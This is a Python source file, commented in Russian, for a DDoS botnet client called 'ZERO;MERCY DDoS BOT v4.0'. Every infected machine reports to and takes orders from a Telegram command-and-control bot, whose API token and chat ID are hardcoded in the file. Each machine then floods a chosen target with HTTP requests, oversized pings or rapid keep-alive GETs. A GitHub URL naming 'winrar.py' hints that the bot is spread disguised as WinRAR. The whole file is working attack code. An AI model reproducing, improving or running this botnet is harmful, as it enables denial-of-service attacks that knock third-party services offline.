#!/usr/bin/env python3
#!/usr/bin/env python3
"""
ZERO;MERCY DDoS BOT v4.0 — Ролевая модель
Тип зомби определяется при активации
"""

import os
import sys
import random
import time
import socket
import requests
import threading
import urllib3
from datetime import datetime

urllib3.disable_warnings()

# ==================== КОНФИГ ====================
GITHUB_RAW = "https://raw.githubusercontent.com/framesashaWORK/superdodos/main/winrar.py"
TELEGRAM_BOT_TOKEN = "7360078356:AAFqx5Hff-HElXCg6gOlnTm6tz54-Kvpumg"
TELEGRAM_CHAT_ID = 1437383892

# Определяем тип зомби при запуске
# 60% — тип1, 20% — тип2, 20% — тип3
zombie_type = random.choices([1, 2, 3], weights=[60, 20, 20])[0]

target = ""
running = True

# ==================== TELEGRAM C&C ====================
def send_message(text):
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        requests.post(url, json={"chat_id": TELEGRAM_CHAT_ID, "text": f"[TYPE{zombie_type}] {text}"}, timeout=5)
    except:
        pass

def telegram_listener():
    global target, running
    last_id = 0
    while running:
        try:
            url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/getUpdates"
            r = requests.get(url, params={"offset": last_id + 1, "timeout": 30}, timeout=35)
            for update in r.json().get("result", []):
                last_id = update["update_id"]
                msg = update.get("message", {})
                if msg.get("chat", {}).get("id") == TELEGRAM_CHAT_ID:
                    text = msg.get("text", "")
                    if text.startswith("/attack"):
                        target = text.split()[1]
                        send_message(f"🎯 Атакуем {target}")
                    elif text == "/stop":
                        target = ""
                        send_message("🛑 Стоп")
                    elif text == "/status":
                        send_message(f"✅ Жив, тип {zombie_type}, цель: {target or 'нет'}")
        except:
            pass
        time.sleep(2)

# ==================== ТИП 1: HTTP/HTTPS ФЛУД ====================
def type1_http_flood():
    global target
    session = requests.Session()
    while running:
        if target:
            try:
                url = target + f"?_={random.randint(1,999999)}&t={time.time()}"
                session.get(url, timeout=3, verify=False)
                session.post(target, data={'x': 'y' * 500}, timeout=3, verify=False)
            except:
                pass
        time.sleep(0.001)

# ==================== ТИП 2: ГИГАНТСКИЕ PING ====================
def type2_ping_flood():
    global target
    # Требует root, иначе просто пропускаем
    if os.geteuid() != 0:
        return
    while running:
        if target:
            try:
                host = target.replace('http://', '').replace('https://', '').split('/')[0]
                # ping с максимальным размером 65,507 байт
                os.system(f"ping -c 1 -s 65507 {host} > /dev/null 2>&1 &")
            except:
                pass
        time.sleep(0.01)

# ==================== ТИП 3: БЫСТРЫЙ СПАМЕР ====================
def type3_fast_spammer():
    global target
    session = requests.Session()
    session.headers.update({'Connection': 'keep-alive'})
    while running:
        if target:
            try:
                # Минимальный запрос, максимальная скорость
                session.get(target, timeout=1, verify=False)
            except:
                pass
        time.sleep(0.0001)  # асинхронная скорость

# ==================== ЗАПУСК ====================
def main():
    send_message(f"🔥 Зомби активирован | Тип: {zombie_type}")
    
    # Запускаем слушателя команд
    threading.Thread(target=telegram_listener, daemon=True).start()
    
    # Запускаем атаку в зависимости от типа
    if zombie_type == 1:
        type1_http_flood()
    elif zombie_type == 2:
        type2_ping_flood()
    else:
        type3_fast_spammer()

if __name__ == "__main__":
    main()
